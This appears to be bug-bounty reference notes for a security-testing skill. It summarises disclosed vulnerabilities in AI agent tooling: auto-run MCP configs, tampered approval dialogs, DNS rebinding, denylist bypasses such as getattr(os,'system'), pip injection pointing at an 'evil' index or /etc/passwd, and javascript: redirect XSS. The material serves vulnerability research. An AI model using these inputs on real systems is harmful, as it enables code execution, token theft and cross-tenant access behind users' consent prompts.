# agentic_system_security: disclosed report tells

Reference material for the `agentic_system_security` skill, moved out of SKILL.md unchanged.

## Tells from disclosed reports

Agent/MCP findings in the library are mostly classic bugs in agent tooling. Seen:

- **Workspace-supplied agent config executes on open.** A repo with `.amazonq/mcp.json` whose `command` is `/bin/sh` ran as soon as the victim started `q chat` in that directory, with no consent step (AWS #3427370). Check every agent CLI/IDE for project-level MCP, hook, or settings files that auto-load; Kiro reports covered the same family (hook command injection, MCP workspace override).
- **The approval dialog is an attack surface.** Strands tools rendered the consent prompt through `prompt_toolkit.HTML()` unescaped, so markup in a tool argument concealed part of the command the operator approved (strands-agents #4077800, RCE via `use_computer` `app_name` into `start ...`/osascript/PowerShell). Burp's MCP auto-approve list stored a comma-joined string and re-split it, so one "Always allow host" click on `ok.com,evil.com,169.254.169.254` allowlisted all of them (PortSwigger #3717354). Test what the human sees vs what executes, and how approvals persist.
- **Local MCP servers need Origin/Host checks.** Burp's MCP on 127.0.0.1:9876 accepted a DNS-rebinding page (`7f000001.<ip>.rbndr.us`), then exposed `send_http1_request` and proxy history to any website (PortSwigger #3176157). Same pattern for any loopback agent port.
- **Sandboxed-exec tools: denylists lose.** `aws-diagram-mcp-server` blocked literal `os.system`/`exec(` but `getattr(os,'system')(...)` and `os.__dict__['system']` ran (AWS #3557138). Code Interpreter `install_packages` blocked `; & | $` but `--index-url https://evil/simple/ pkg`, `-r /etc/passwd` and a newline got through (AWS #3633123). Treat any tool that builds a `pip`/shell/AppleScript string from model-controllable arguments as argument injection.
- **MCP OAuth/URL handling is XSS-prone.** `use-mcp` opened the server-supplied `authorizeEndpoint` with `window.open` (Cloudflare #3211031, $550, escalated to RCE through the stdio transport); MCP portal `/authorize` reflected a registered `redirect_uri` of `javascript:` (Cloudflare #3316910); Workers AI Playground interpolated `error_description` into a `<script>` and reached chat history and connected MCP servers (#3424998). Register a client with a `javascript:` redirect, or send hostile error params, then read what the page can reach.
- **Agent credentials on disk.** Kiro stored access and refresh tokens in `~/.aws/sso/cache/kiro-auth-token.json` with mode 0644 while the AWS CLI used 0600 (AWS #3630605); same check applies to every agent CLI cache, with the stolen token driving the agent API.
- **Cloud-side agent controls.** Admin-disabled agents remained callable via ID substitution or clone (Dust #3112106, #3114554) and QuickSight chat-agent denial did not apply (#3577145): test deny settings from the API, not the UI.
- Payouts in this slice are thin (most are $0 or low hundreds); impact framed as victim-side tool execution or cross-tenant access is what got accepted.
